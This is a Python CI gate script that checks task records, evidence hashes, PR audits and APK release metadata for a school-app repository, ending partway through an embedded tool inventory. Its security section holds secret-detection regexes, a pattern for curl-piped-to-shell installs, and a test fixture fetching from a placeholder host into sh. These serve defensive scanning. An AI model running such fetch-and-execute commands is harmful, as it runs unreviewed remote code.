"""FERS 1.0 — only committed trees; no write, signing or release permission."""
import hashlib
import json
import os
import re
import subprocess
import sys
import urllib.request

REPO = "bostikpet/Skolni-partak"
BASE = "84655ac8b0bef115409fb568188456a29d86e45b"
APK = "fers/apk.json"
FIRST = "688a76aa1eeaa61d86d1c10efbcd4805163ab9de4cc8e917b0ce90ba10e71ca5"
ROAD = "docs/ROADMAP.md"
HISTORY = "media/released.json"
LOCK = ".github/project-rules.sha256"
CORE = {".github/workflows/fers-release.yml", "fers/check.py", "fers/test.py", "docs/FERS.md", ".github/workflows/fers.yml"}
POINTS = {f"S{i:02}" for i in range(1, 9)}
DOMAINS = {
    "apk": {"APK", "DATA", "MIGRATION", "ANDROID", "SIGNATURE"},
    "book": {"SVP", "PEDAGOGY", "LICENSE", "VERSIONS", "MIGRATION", "DATA"},
    "controls": set(), "records": set()
}


def require(ok, reason):
    if not ok:
        raise ValueError(reason)


def unique(pairs):
    require(len(dict(pairs)) == len(pairs), "duplicate key")
    return dict(pairs)


def parse(s):
    return json.loads(s, object_pairs_hook=unique)


def git(*args):
    return subprocess.check_output(["git", *args])


def sha(b):
    return hashlib.sha256(b).hexdigest()


def blob(ref, path):
    require(re.fullmatch(r"[a-zA-Z0-9_./-]+", path) and not path.startswith("/")
            and not set(path.split("/")) & {"", ".", ".."}, "unsafe evidence path")
    meta = git("ls-tree", ref, "--", path)
    require(meta.startswith((b"100644 blob ", b"100755 blob ")), "missing or indirect " + path)
    data = git("show", ref + ":" + path)
    require(data.strip(), "empty " + path)
    return data


def register(raw):
    parts = re.split(r"(?m)^### (APP-[0-9]{3,}) ", raw.decode())
    rows = unique(list(zip(parts[1::2], parts[2::2])))
    require({f"APP-{i:03}" for i in range(1, 7)} <= rows.keys(), "lost APP")
    for item in rows.values():
        require("**Stav" in item and "**Ověření" in item, "missing acceptance")
    return rows


def history(old, new):
    require(all(new.get(k) == v for k, v in old.items()), "lost release")


def regression(path):
    name = path.split("/")[-1]
    return bool(re.fullmatch(r"(?:[A-Za-z0-9_]*(?:Test|Tests|TestCase)|Test[A-Z]\w*)[.]java"
                             r"|(?:test(?:[._-]\w+)*|[\w.-]+[_-]tests?)[.](?:py|sh)"
                             r"|(?:check|run-tests)(?:[-_]\w+)*[.]sh", name))


def controls(base, paths, read=blob):
    if base == BASE:
        require(paths == CORE | {APK, "fers/tasks/FERS-1.json"}, "bootstrap boundary")
        require(sha(read("HEAD", APK)) == FIRST, "initial APK")
    else:
        require(not paths & CORE, "protected FERS control")
        for path in CORE:
            require(read(base, path) == read("HEAD", path), "FERS integrity")
    require(all(p in CORE or p == APK or p.startswith("fers/tasks/")
                for p in paths if p.startswith("fers/")), "unknown FERS control")


def versions(old, new):
    require(isinstance(new, list) and new and new[:len(old)] == old
            and len(new) <= len(old)+1, "APK history")
    last = ()
    for row in new:
        require(set(row) == {"version","sha256","commit","tag","asset"}
                and re.fullmatch(r"(?:0|[1-9]\d*)(?:[.](?:0|[1-9]\d*)){3}", row["version"])
                and re.fullmatch("[a-f0-9]{64}", row["sha256"])
                and re.fullmatch("[a-f0-9]{40}", row["commit"])
                and re.fullmatch("[A-Za-z0-9][A-Za-z0-9._-]*", row["tag"])
                and type(row["asset"]) is int and row["asset"] > 0, "APK identity")
        current = tuple(map(int, row["version"].split(".")))
        require(current > last, "APK rollback")
        last = current
    for field in ("tag","asset","sha256"):
        require(len({r[field] for r in new}) == len(new), "APK reuse")
    return new[-1]


def scope(paths):
    kinds = set()
    for path in paths:
        if path == APK:
            kinds.add("apk")
        elif path in CORE or path.startswith("fers/"):
            continue
        if path in ("docs/HANDOVER.md", ROAD):
            kinds.add("records")
        elif path == HISTORY or path.startswith(("content/", "public-books/", "ucivo/", "books/")):
            kinds.add("book")
        else:
            kinds.add("apk")
    if len(kinds) > 1:
        kinds.discard("records")
    require(len(kinds) <= 1, "separate application and content")
    return next(iter(kinds), "controls")


def validate(t, base, paths, before, after):
    kind = "controls" if base == BASE else scope(paths)
    require(t["base"] == base and t["kind"] == kind, "stage base or scope")
    require(t["owner"].strip() and t["request"].strip(), "missing assignment")
    require(len(paths) == len(t["paths"]) and set(t["paths"]) == paths, "changed paths")
    require(before.keys() <= after.keys(), "removed requirement")
    changed = {k for k in after if after[k] != before.get(k)}
    if "maintenance" in t:
        maintenance_scope(t, paths)
    else:
        require(base == BASE or not any(p.startswith("fers/") and p != APK
                and not p.startswith("fers/tasks/") for p in paths), "FERS guard")
    require(isinstance(t["fixes"], dict), "regressions")
    for key, path in t["fixes"].items():
        require(key in t["points"] and path in t["points"][key]["evidence"]
                and path in paths and regression(path), "missing regression")
    required = POINTS | DOMAINS[kind] | changed
    require(required <= t["points"].keys() <= required | after.keys(), "incomplete points")
    for key, row in t["points"].items():
        require(row["acceptance"].strip() and isinstance(row["evidence"], dict)
                and row["evidence"], "no evidence " + key)
    if "routine" in t:
        require(t["routine"] == {"risk":False,"significant":False,"discrepancy":False}
                and all(v is False for v in t["routine"].values()) and not t["fixes"]
                and paths == {"docs/HANDOVER.md", "fers/tasks/" + t["id"] + ".json"}
                and "docs/HANDOVER.md" in t["points"]["S07"]["evidence"], "not routine")
    if base == BASE:
        require(t["id"] == "FERS-1" and kind == "controls"
                and paths == CORE | {APK, "fers/tasks/FERS-1.json"}, "bootstrap boundary")


def maintenance_scope(task, paths):
    record = "fers/tasks/" + task["id"] + ".json"
    require(task["kind"] == "controls" and task.get("maintenance") is True
            and "routine" not in task and task["base"] != BASE
            and re.fullmatch(r"[A-Z][A-Z0-9-]+", task["id"]), "invalid maintenance")
    require(record in paths and paths & CORE and paths <= CORE | {record}
            and task["paths"] == sorted(paths), "maintenance scope")
    return sorted(paths)


def maintenance_binding(task, tree, pr):
    return dict(repository=REPO, branch="main", pr=pr, base=task["base"], tree=tree,
                paths=maintenance_scope(task, set(task["paths"])))


def stage(base, maintenance=False):
    require(re.fullmatch("[a-f0-9]{40}", base), "base")
    git("merge-base", "--is-ancestor", base, "HEAD")
    paths = set(git("diff", "--no-renames", "--name-only", "-z", base, "HEAD").decode().split("\0")[:-1])
    tasks = [p for p in paths if p.startswith("fers/tasks/")]
    require(len(tasks) == 1 and not git("ls-tree", base, "--", tasks[0]), "one new task")
    t = parse(blob("HEAD", tasks[0]))
    require(tasks[0] == "fers/tasks/" + t["id"] + ".json", "task identity")
    if maintenance and "maintenance" in t:
        maintenance_scope(t, paths)
        for path in paths:
            require(git("ls-tree", "HEAD", "--", path).startswith(b"100644 blob "),
                    "maintenance requires regular files")
            if path in CORE:
                require(git("ls-tree", base, "--", path).startswith(b"100644 blob "),
                        "missing trusted control")
    else:
        controls(base, paths)
        require("maintenance" not in t, "maintenance not enabled")
    security(SECURITY)
    old, new = [register(blob(r, ROAD)) for r in (base, "HEAD")]
    validate(t, base, paths, old, new)
    if "routine" in t:
        require(blob("HEAD", "docs/HANDOVER.md").startswith(blob(base, "docs/HANDOVER.md")),
                "routine must append")
    if base != BASE:
        previous = parse(blob(base, "fers/tasks/FERS-1.json"))
        for k in POINTS:
            require(previous["points"][k]["acceptance"] == t["points"][k]["acceptance"], "lost standard")
    history(*(parse(blob(r, HISTORY)) for r in (base, "HEAD")))
    old_refs = [] if base == BASE else parse(blob(base, APK))
    refs = parse(blob("HEAD", APK))
    ref = versions(old_refs, refs)
    if APK in paths:
        require(len(refs) == len(old_refs)+1 and ref["sha256"].encode() in blob("HEAD", "docs/HANDOVER.md"),
                "APK handover")
        if base != BASE:
            require("docs/HANDOVER.md" in paths and APK in t["points"]["APK"]["evidence"],
                    "APK evidence")
    proofs = {}
    for row in t["points"].values():
        for path, digest in row["evidence"].items():
            if path not in proofs:
                proofs[path] = sha(blob("HEAD", path))
            require(proofs[path] == digest, "stale evidence " + path)
    require(CORE | {LOCK, ROAD, HISTORY, APK} <= proofs.keys(), "missing control evidence")
    tree = git("rev-parse", "HEAD^{tree}").decode().strip()
    print(json.dumps(dict(stage=t["id"], base=base, tree=tree, points=list(t["points"]),
                          evidence=proofs, registry=list(new)), sort_keys=True), flush=True)
    return t, tree


def api(path):
    req = urllib.request.Request("https://api.github.com/repos/" + REPO + "/" + path,
                                 headers={"Authorization": "Bearer " + os.environ["GH_TOKEN"]})
    with urllib.request.urlopen(req, timeout=20) as res:
        return parse(res.read())


def approval(t, tree, pr, comment):
    require(comment["issue_url"] == f"https://api.github.com/repos/{REPO}/issues/{pr}", "foreign PR")
    body = comment["body"]
    a = parse(body)
    require(a["tree"] == tree and a["auditor"] == "Ferda" and a["decision"] == "PASS"
            and a["findings"] == [], "audit incomplete")
    require(a["checks"].keys() == t["points"].keys() and all(
        isinstance(v, str) and v.strip() and any(p in v for p in t["points"][k]["evidence"])
        for k, v in a["checks"].items()), "audit evidence")
    require(set(a.get("runs", {})) == DOMAINS[t["kind"]], "domain test evidence")
    if "maintenance" in t:
        require(a.get("maintenance") == maintenance_binding(t, tree, pr), "different maintenance scope")
        user = comment["user"]
        require(user["type"] == "User" and user["login"].lower() == REPO.split("/")[0],
                "expected owner's relay of Ferda audit")
        require(comment["created_at"] == comment["updated_at"], "edited audit")
    return f"{tree}:{pr}:{comment['id']}:" + sha(body.encode())


def target(branch):
    require(re.fullmatch(r"main|(?:dev|content|release|apk|books|ci|fix|test)/[\w./-]+", branch),
            "unsupported release branch")
    return branch


def verify(t, tree, pr, pin, get, branch="main"):
    require(re.fullmatch(tree + ":" + str(pr) + r":[1-9][0-9]*:[a-f0-9]{64}", pin),
            "missing or stale owner FERS_APPROVAL")
    p = get("pulls/" + str(pr))
    require(p["base"]["ref"] == target(branch) and p["base"]["sha"] == t["base"]
            and p["head"]["sha"] == git("rev-parse", "HEAD").decode().strip()
            and get("git/ref/heads/" + branch)["object"]["sha"] == t["base"], "stale PR")
    comment = get("issues/comments/" + pin.split(":")[2])
    require(pin == approval(t, tree, pr, comment), "owner pin")
    if "maintenance" in t:
        require(branch == "main" and p["head"]["repo"]["full_name"] == REPO,
                "maintenance only on main in this repository")
    for number in set(parse(comment["body"]).get("runs", {}).values()):
        require(type(number) is int and number > 0, "invalid run")
        run = get(f"actions/runs/{number}")
        require(run["head_sha"] == p["head"]["sha"] and run["status"] == "completed"
                and run["conclusion"] == "success", "failed or stale run")


def baseline(get, row):
    release = get("releases/tags/" + row["tag"])
    require(release["tag_name"] == row["tag"] and not release["draft"]
            and release["target_commitish"] == row["commit"]
            and get("git/ref/tags/" + row["tag"])["object"]["sha"] == row["commit"],
            "release source")
    assets = [a for a in release["assets"] if a["name"] == "Skolni-partak-"+row["version"]+".apk"]
    require(len(assets) == 1 and assets[0]["id"] == row["asset"]
            and assets[0]["digest"] == "sha256:" + row["sha256"], "release baseline")
    print("PASS APK baseline metadata", row["tag"], row["sha256"])


def receipt(pr, branch, base, source, tree, run, attempt, audit):
    return "FERS-v1 " + " ".join(map(str, (REPO, pr, branch, base, source, tree, run, attempt, audit)))


def reviewed_run(get, branch, head, tree):
    prs = [p for p in get("commits/" + head + "/pulls") if p["merge_commit_sha"] == head
           and p["merged_at"] and p["base"]["ref"] == branch]
    require(len(prs) == 1, "release requires merged PR")
    pr = prs[0]
    source, base = pr["head"]["sha"], pr["base"]["sha"]
    merged = get("git/commits/" + head)
    require(merged["tree"]["sha"] == tree == get("git/commits/" + source)["tree"]["sha"],
            "unreviewed release tree")
    require(merged["parents"][0]["sha"] == base, "wrong merge base")
    listing = get("actions/workflows/fers.yml/runs?event=pull_request&head_sha=" + source)
    runs = listing["workflow_runs"]
    require(len(runs) == listing["total_count"] and runs, "incomplete run history")
    # Never select an older green run after a newer failure or an ambiguous association.
    run = max(runs, key=lambda r: r["id"])
    require(run["head_sha"] == source and run["head_branch"] == pr["head"]["ref"]
            and run["repository"]["full_name"] == run["head_repository"]["full_name"] == REPO
            and run["event"] == "pull_request" and run["path"] == ".github/workflows/fers.yml"
            and run["status"] == "completed" and run["conclusion"] == "success"
            and run["updated_at"] <= pr["merged_at"], "no approved FERS run")
    links = run["pull_requests"]
    require(links == [] or (len(links) == 1 and links[0]["number"] == pr["number"]
            and links[0]["base"]["sha"] == base), "conflicting PR link")
    result = get(f"actions/runs/{run['id']}/attempts/{run['run_attempt']}/jobs")
    jobs = result["jobs"]
    require(len(jobs) == result["total_count"], "incomplete jobs")
    checked = {}
    names = ["checks", "fers-gate"]
    if any(j["name"] == "fers-preflight" for j in jobs):
        names.append("fers-preflight")
    for name in names:
        matches = [j for j in jobs if j["name"] == name]
        require(len(matches) == 1, "missing or duplicate " + name)
        job = matches[0]
        require(job["run_id"] == run["id"] and job["run_attempt"] == run["run_attempt"]
                and job["head_sha"] == source and job["status"] == "completed"
                and job["conclusion"] == "success" and job["completed_at"] <= pr["merged_at"],
                "invalid " + name)
        checked[name] = job["id"]
    return pr, run, checked


def distribution(get, branch, head, tree):
    require(get("git/ref/heads/" + target(branch))["object"]["sha"] == head, "stale release")
    pr, run, jobs = reviewed_run(get, branch, head, tree)
    notes = get(f"check-runs/{jobs['fers-gate']}/annotations?per_page=100")
    proofs = [n["message"] for n in notes if n["message"].startswith("FERS-v1 ")]
    require(len(notes) < 100 and len(proofs) == 1, "missing or ambiguous gate receipt")
    base, source = pr["base"]["sha"], pr["head"]["sha"]
    tasks = git("diff", "--name-only", base, head, "--", "fers/tasks").decode().splitlines()
    require(len(tasks) == 1, "ambiguous task")
    task = parse(blob(head, tasks[0]))
    require(task["base"] == base, "wrong task base")
    if "maintenance" in task:
        require("fers-preflight" in jobs and branch == "main" and "routine" not in task,
                "missing maintenance preflight")
    audit = "routine"
    if "routine" not in task:
        audit = proofs[0].split()[-1]
        require(re.fullmatch(r"[1-9][0-9]*:[a-f0-9]{64}", audit), "invalid audit reference")
        comment = get("issues/comments/" + audit.split(":")[0])
        require(approval(task, tree, pr["number"], comment) == f"{tree}:{pr['number']}:{audit}",
                "changed audit")
    require(proofs[0] == receipt(pr["number"], branch, base, source, tree, run["id"],
                                 run["run_attempt"], audit), "wrong gate receipt")
    baseline(get, parse(blob("HEAD", APK))[-1])
    print("PASS reviewed commit", head)
    return task["kind"]


# FERS 1.1 SECURITY. Read tracked bytes, never execute scanned input.
import pathlib

SECRET = re.compile(rb"-----BEGIN (?:RSA |EC |OPENSSH |ENCRYPTED )?PRIVATE KEY-----[\r\n]+[A-Za-z0-9+/]{16,}|(?:gh[pousr]_|github_pat_)[a-zA-Z0-9_]{30,}|AKIA[A-Z0-9]{16}|(?i:password|api_key|storepass|token)\s*[:=]\s*['\"][A-Za-z0-9_+/=-]{16,}['\"]")
INSTALL = re.compile(r"(?i)(?:curl|wget)\b[^\n]*\|\s*(?:sudo\s+)?(?:ba)?sh\b|(?:pip3?|npm)\s+install\s+(?:https?:|git\+)|\b(?:npx|iex|invoke-expression)\s")
SKILL = re.compile(r"(?i)(^|/)(skills?|SKILL\.md|plugins?|\.cursor|\.agents|\.claude|\.codex|\.mcp\.json|mcp\.json|copilot-instructions\.md|AGENTS(?:\.override)?\.md)(/|$)")
KEY = re.compile(r"(?i)\.(?:p12|pfx|jks|keystore|key|pem)$")

def risks(path, raw):
    issues=set()
    if KEY.search(path) or SECRET.search(raw):
        issues.add("SEC-06")
    if SKILL.search(path) and path!="AGENTS.md":
        issues.add("SEC-01")
    text=raw.decode("utf8","replace")
    if INSTALL.search(text):
        issues.add("SEC-03")
    if path.startswith(".github/workflows/"):
        if re.search(r"write-all|\b[\w-]+:\s*write\b",text):
            issues.add("SEC-04")
        if re.search(r"pull_request_target|continue-on-error:\s*true|\$\{\{\s*github\.event\.(?:issue|comment|pull_request)\.(?:body|title)",text):
            issues.add("SEC-05")
        for action in re.findall(r"\buses:\s*([^\s#]+)",text):
            if not re.fullmatch(r"[\w./-]+@[0-9a-f]{40}",action):
                issues.add("SEC-05")
    return issues

def secure_tools(tools, release):
    if not tools or any(t["status"] not in ("pending","blocked","approved")
                        or (t["status"]=="approved" and not t.get("approval")) for t in tools):
        raise ValueError("SEC-07 invalid inventory")
    if release and any(t["status"]!="approved" for t in tools):
        raise ValueError("SEC-07/08 missing tool approval")

def release_inventory(tools, approved_digest):
    # A single reviewed FERS task covers the exact set, never future additions.
    digest=hashlib.sha256(json.dumps(tools,sort_keys=True).encode()).hexdigest()
    if digest!=approved_digest:
        raise ValueError("SEC-07 changed tool inventory")
    active=[]
    for tool in tools:
        if tool.get("scope")=="legacy-only" and tool["status"]=="blocked":
            continue
        if tool["status"]=="pending":
            tool=dict(tool,status="approved",approval="FERS-11@main:"+digest)
        active.append(tool)
    secure_tools(active,True)

def check_release(policy, digest):
    release_inventory(policy["tools"],digest)
    if policy["quarantine"]:
        raise ValueError("SEC-08 active release risk")

def release_clearance(policy):
    # Never trust a proposed approval from the PR itself.
    record=subprocess.check_output(["git","show","origin/main:fers/tasks/FERS-11.json"])
    check_release(policy,json.loads(record)["toolReview"]["sha256"])

def security(policy, release=False):
    errors=set()
    if policy["skills"]:
        raise ValueError("SEC-01 external skills require separate review")
    paths=subprocess.check_output(["git","ls-files","-z"]).decode().split("\0")[:-1]
    expected=policy["files"]
    for path in paths:
        p=pathlib.Path(path)
        if p.is_symlink() or not p.is_file():
            errors.add("SEC-02")
            continue
        raw=p.read_bytes()
        if path in expected or path.startswith(".github/") or p.suffix.lower() in (
                ".sh",".py",".ps1",".bat",".cmd",".kts",".gradle",".jar",".toml",".lock",
                ".yml",".yaml",".js",".mjs",".cjs",".exe",".so") or p.name in (
                "package.json","gradlew","Dockerfile","Makefile","requirements.txt","gradle-wrapper.properties") or raw.startswith(b"#!"):
            if path not in policy["self"] and expected.get(path)!=hashlib.sha256(raw).hexdigest():
                errors.add("SEC-02/07 unreviewed input "+path)
        found=risks(path,raw)
        # Exact pre-existing legacy files are quarantined for preflight only.
        if expected.get(path)==hashlib.sha256(raw).hexdigest():
            found-=set(policy["exceptions"].get(path,[])) & {"SEC-04","SEC-05"}
        errors.update(found)
    if expected.keys()-set(paths):
        errors.add("SEC-02 missing input")
    if errors:
        raise ValueError(", ".join(sorted(errors)))
    secure_tools(policy["tools"],False)
    proposal=json.loads(pathlib.Path("fers/tasks/FERS-11.json").read_text())
    actual=hashlib.sha256(json.dumps(policy["tools"],sort_keys=True).encode()).hexdigest()
    if proposal["toolReview"]["sha256"]!=actual:
        raise ValueError("SEC-07 review does not match inventory")
    if release:
        release_clearance(policy)
    print("SEC structural checks passed; release review required" if not release else "SEC release checks passed")

def history_security():
    objects={}
    for line in subprocess.check_output(["git","rev-list","--objects","--all"]).splitlines():
        oid,_,name=line.partition(b" ")
        objects[oid]=name
    checked=hits=0
    with subprocess.Popen(["git","cat-file","--batch"],stdin=subprocess.PIPE,stdout=subprocess.PIPE) as proc:
        for oid,name in objects.items():
            proc.stdin.write(oid+b"\n")
            proc.stdin.flush()
            _,kind,size=proc.stdout.readline().split()
            raw=proc.stdout.read(int(size))
            proc.stdout.read(1)
            if kind==b"blob":
                checked+=1
                hits+=bool(KEY.search(name.decode(errors="replace")) or SECRET.search(raw))
        proc.stdin.close()
    print("history blobs",checked,"alerts",hits)
    if hits or proc.returncode:
        raise ValueError("SEC-06 review required")

def security_tests():
    tools=[dict(name="fixture",version="1",status="pending"),
           dict(name="unused",scope="legacy-only",status="blocked")]
    def digest(rows):
        return hashlib.sha256(json.dumps(rows,sort_keys=True).encode()).hexdigest()
    check_release(dict(tools=tools,advisory=["minor"],quarantine=[]),digest(tools))
    try:
        check_release(dict(tools=tools,quarantine=["active"]),digest(tools))
    except ValueError:
        pass
    else:
        raise ValueError("SEC-08 ignored quarantine")
    blocked=[dict(name="fixture",status="blocked")]
    for rows,pin in [(tools,""),(tools[:1],digest(tools)),(blocked,digest(blocked))]:
        try:
            release_inventory(rows,pin)
        except ValueError:
            continue
        raise ValueError("SEC-07/08 invalid review accepted")
    wf=".github/workflows/test.yml"
    for code,path,text in [
        ("SEC-01",".agents/skills/demo/SKILL.md","fixture"),
        ("SEC-03","sample.sh","curl https://example.invalid/x | "+"sh"),
        ("SEC-04",wf,"permissions: write-all"),
        ("SEC-05",wf,"uses: test/action@v1"),
        ("SEC-06","sample.txt","gh"+"p_"+"x"*36)]:
        if code not in risks(path,text.encode()):
            raise ValueError("negative test "+code)
    if risks(wf,("uses: test/action@"+"a"*40).encode()):
        raise ValueError("SEC-05 false positive")
    secure_tools([dict(status="approved",approval="synthetic")],True)
    try:
        secure_tools([dict(status="pending")],True)
    except ValueError:
        print("13 SEC fixtures passed")
        return
    raise ValueError("SEC-08 failed open")

SECURITY=json.loads(r'''{
  "base": "27dc17aa9f7103463bd35ec67c7f83794b751ed0",
  "tools": [
    {
      "name": "actions/checkout",
      "version": "11d5960a326750d5838078e36cf38b85af677262",
      "source": "https://github.com/actions/checkout",
      "purpose": "checkout",
      "permissions": "job token per locked workflow",
      "sha256": null,
      "status": "pending",
      "approval": null
    },
    {
      "name": "actions/checkout",
      "version": "v4",
      "source": "https://github.com/actions/checkout",
      "purpose": "checkout",
      "permissions": "job token per locked workflow",
      "sha256": null,
      "status": "blocked",
      "approval": null,
      "scope": "legacy-only"
    },
    {
      "name": "actions/download-artifact",
      "version": "d3f86a106a0bac45b974a628896c90dbdf5c8093",
      "source": "https://github.com/actions/download-artifact",
      "purpose": "download-artifact",
      "permissions": "job token per locked workflow",
      "sha256": null,
      "status": "pending",
      "approval": null
    },
    {
      "name": "actions/upload-artifact",
      "version": "ea165f8d65b6e75b540449e92b4886f43607fa02",
      "source": "https://github.com/actions/upload-artifact",
      "purpose": "upload-artifact",
      "permissions": "job token per locked workflow",
      "sha256": null,
      "status": "pending",
      "approval": null
    },
    {
      "name": "actions/upload-artifact",
      "version": "v4",
      "source": "https://github.com/actions/upload-artifact",
      "purpose": "upload-artifact",
      "permissions": "job token per locked workflow",
      "sha256": null,
      "status": "blocked",
      "approval": null,
      "scope": "legacy-only"
    },
    {
      "name": "reactivecircus/android-emulator-runner",
      "version": "a421e43855164a8197daf9d8d40fe71c6996bb0d",
      "source": "https://github.com/reactivecircus/android-emulator-runner",
      "purpose": "android-emulator-runner",
      "permissions": "job token per locked workflow",
      "sha256": null,
      "status": "pending",
      "approval": null
    },
    {
      "name": "reactivecircus/android-emulator-runner",
      "version": "v2",
      "source": "https://github.com/reactivecircus/android-emulator-runner",
      "purpose": "android-emulator-runner",
      "permissions": "job token per locked workflow",
      "sha256": null,
      "status": "blocked",
      "approval": null,
      "scope": "legacy-only"
    },
    {
      "name": "python3",
      "version": "runner image (unresolved)",
      "source": "https://github.com/actions/runner-images",
      "purpose": "CI",
      "permissions": "job sandbox",
      "sha256": null,
      "status": "pending",
      "approval": null
    },
    {
      "name": "gh",
      "version": "runner image (unresolved)",
      "source": "https://github.com/actions/runner-images",
      "purpose": "CI",
      "permissions": "job sandbox",
      "sha256": null,
      "status": "pending",
      "approval": null
    },
    {
      "name": "git",
      "version": "runner image (unresolved)",
      "source": "https://github.com/actions/runner-images",
      "purpose": "CI",
      "permissions": "job sandbox",
      "sha256": null,
      "status": "pending",
      "approval": null
    },
    {
      "name": "Java",
      "version": "runner image (unresolved)",
      "source": "https://github.com/actions/runner-images",
      "purpose": "CI",
      "permissions": "job sandbox",
      "sha256": null,
      "status": "pending",
      "approval": null
    },
    {
      "name": "Android SDK",
      "version": "runner image (unresolved)",
      "source": "https://github.com/actions/runner-images",
      "purpose": "CI",
      "permissions": "job sandbox",
      "sha256": null,
      "status": "pending",
      "approval": null
    },
    {
      "name": "apksigner",
      "version": "runner image (unresolved)",
      "source": "https://github.com/actions/runner-images",
      "purpose": "CI",
      "permissions": "job sandbox",
      "sha256": null,
      "status": "pending",
      "approval": null
    },
    {
      "name": "Pillow",
      "version": "11.3.0",
      "source": "https://pypi.org/project/Pillow",
      "purpose": "image processing",
      "permissions": "read input/write generated files",
      "sha256": null,
      "status": "blocked",
      "approval": null,
      "scope": "legacy-only"
    },
    {
      "name": "Pillow",
      "version": "12.3.0",
      "source": "https://pypi.org/project/Pillow",
      "purpose": "image processing",
      "permissions": "read input/write generated files",
      "sha256": null,
      "status": "blocked",
      "approval": null,
      "scope": "legacy-only"
    },
    {
      "name": "CairoSVG",
      "version": "2.8.2",
      "source": "https://pypi.org/project/CairoSVG",
      "purpose": "image processing",
      "permissions": "read input/write generated files",
      "sha256": null,
      "status": "blocked",
      "approval": null,
      "scope": "legacy-only"
    }
  ],
  "skills": [],
  "files": {
    ".github/ build.yml": "131522e3602beac1d1ebfe40c4515b272fe8f1bbbde9c812df089c957993532f",
    ".github/CODEOWNERS": "858306d7a4fae0295d762c60f332c19516450c3ed1768cb020631c877210f27b",
    ".github/project-rules.sha256": "1963694239183620d1615ae51ed3739e2054b11083e8393c1969aa5e4273d3c7",
    ".github/scripts/check_project_rules.py": "2bea365386176419aaa615cc6b936c208918b6b77b19dd2fca3ff0a16814fd9f",
    ".github/workflows/book-upgrades.yml": "45940f015cc25986280ad6bd3b85952116c933a346ca4880733b532df543ce3f",
    ".github/workflows/build.ymlbuild-old.txt": "bbb0b54373838376b37d423bee64f41adf75eed80a5a0395b1b160c705cc933c",
    ".github/workflows/fers-release.yml": "8e497e05a11b1a2f020d39da294fd371242c8e2004e4b1f9921f020d90ca8927",
    ".github/workflows/fers.yml": "6552822cf8dbcfe0623ac9dd4d7f5b762549cbfa5ce5a5b091972b39777e571d",
    ".github/workflows/pdf-probe.yml": "c675e086002b6aeaeb05b7fb1dce0ef4c0de1952310ba07a27d2447764e05b49",
    ".github/workflows/project-rules-guard.yml": "94c049d1e7cddcb3a3b4279bd693d51cc8c0aad22d9570080c66226c9c010d15",
    ".github/workflows/release-0877.yml": "1932495b24ee532bfa9fce371706ad8d61ebd29d1dcae88acf67f07f4d22906c",
    ".github/workflows/release-0878.yml": "3629e3e07f9e214a5e10fffffb8563f63920d9a25b11f0b09fd0dace376ae8cd",
    ".github/workflows/release-0879.yml": "b64f557780089ddf89e6fcb861fcbf0adaf784926e98bb110cea50b9afb680ed",
    ".github/workflows/release-0880.yml": "f64488474f7419d9d28e6c79f288a1676f6220f9a61373c5e3061df09c200afa",
    ".github/workflows/release-0881.yml": "308ae18da4d44f503c9faf2f4abba3df9009a166f8dbac5f58ea61546b124b88",
    ".github/workflows/release-0882.yml": "983388dcee6c6ebe03dcdf3bc2cea734b90ca5ca0575c724eaca6e143789c950",
    ".github/workflows/skolni-content-builder-v1.yml": "b76b85c4144283c96b4b32ae34160546bbf8acf9dad80f9a0c6e7b5754aa4b16",
    ".github/workflows/skolni-parallel.yml": "8c38d1792114d814b6f51e20774ada2cdda0050d96e3203e77fb1cd5301d7f86",
    ".github/workflows/skolni-v04-pdf-r2(1).yml": "8453a6b4ab50c2670f9982e3729558831725b15babc52e0a7d8918664cee79bd",
    ".github/workflows/skolni-v04-pdf.yml": "4a7239b6b3be21e501cc7b7cfb26d83ced584a6cb6c988a83cdb21ac089e6608",
    ".github/workflows/skolni-v05-dejepis-pilot(1).yml": "6628ad30ad9050369a493506295f1274255b2c5a2ea7505ffc018d8beb80db2e",
    ".github/workflows/skolni-v06-8-predmetu.yml": "06c85cc4309bbead0e474bef9201fd1ca4ac19ee4860f92e745f48453554dbe1",
    ".github/workflows/skolni-v07-univerzalni-ucivo.yml": "114031bcc63c7d041ebd08beef571e9a2e5330676dc7de33285e3ce8209c4472",
    ".github/workflows/skolni-v08-zalohy.yml": "b3e83a91316a6f34dc1aabb27d6da06c02aff89920c6f8d2a156d2dfdacdd4e3",
    ".github/workflows/skolni-v081-obnova.yml": "b1f20f7bc2514cb397469f9b69280e30b609e248816ecfffbd8a1fabbd4578ce",
    ".github/workflows/skolni-v082-statistiky.yml": "294ca6249677efd925f61d00e73193098262489e970e86034892fc76bf49ffbd",
    ".github/workflows/skolni-v083-obtiznost.yml": "f41284dd6911efc77bc8cc5953578d8a8fbd69258a106bce0869e92f40bb13cd",
    ".github/workflows/skolni-v0831-automaticke-testy-r2.yml": "77847f420af066591d35c09d166a23693dc469beb562f3e7217fd775cc237ad4",
    ".github/workflows/skolni-v0831-automaticke-testy.yml": "46930e565d4f4077e8264255fcdacf800a3d517d76d1f8a04ece8f87049ced6e",
    ".github/workflows/skolni-v084-inteligentni-procvicovani.yml": "1e6c766dfa2bfdc50a9e70f098eaf686f5a6183279ba1e16653c49a3b1ccdd10",
    ".github/workflows/skolni-v085-obrazkovy-atlas.yml": "6a6f3b961fa25b0e9024beec3622aeb3961ade08aceff17e6b5b8fc7f955d6e7",
    ".github/workflows/skolni-v086-interaktivni-ucebnice-r2.yml": "a8f4c71b581087f0d9765a1b5242e7a994ff18a96c41057a95a22f6e3162d95b",
    ".github/workflows/skolni-v086-interaktivni-ucebnice.yml": "efa3650094bfadea70451e093421170c8006e63d2380c7bc99fec2f8d4fc2fcc",
    ".github/workflows/skolni-v0861-kontrola-obrazku-r2.yml": "4ebdb2f2920ea98f880d29d0f03cf2ef6dec49bf5379b14d957f2e101ce79506",
    ".github/workflows/skolni-v0861-kontrola-obrazku.yml": "7dc869839a9985c4f431ec65d0cde973af7bd3cf8a4ae2d377213ee08744ac17",
    ".github/workflows/skolni-v0861-ucebnice-mekkysi-r2.yml": "607bc198eede993c744766d6958739b40b27c7cf6e782e25c5b3068ec74d29ad",
    ".github/workflows/skolni-v0861-ucebnice-mekkysi.yml": "cafcea2094df33b4d67a116765e226b8e1737b310db2409fad685e9b45a9f156",
    ".github/workflows/skolni-v0862-univerzalni-import-r1.yml": "e1cd8495ce446de5a5adcb45c3956dc57ffab43742a8aa3f05fe46378f79b1af",
    ".github/workflows/skolni-v0862-zverejneni-apk.yml": "e3097482ceb9f9d50ac92f482af90e67f3a7beb3befdfb52bef0acc5748d5562",
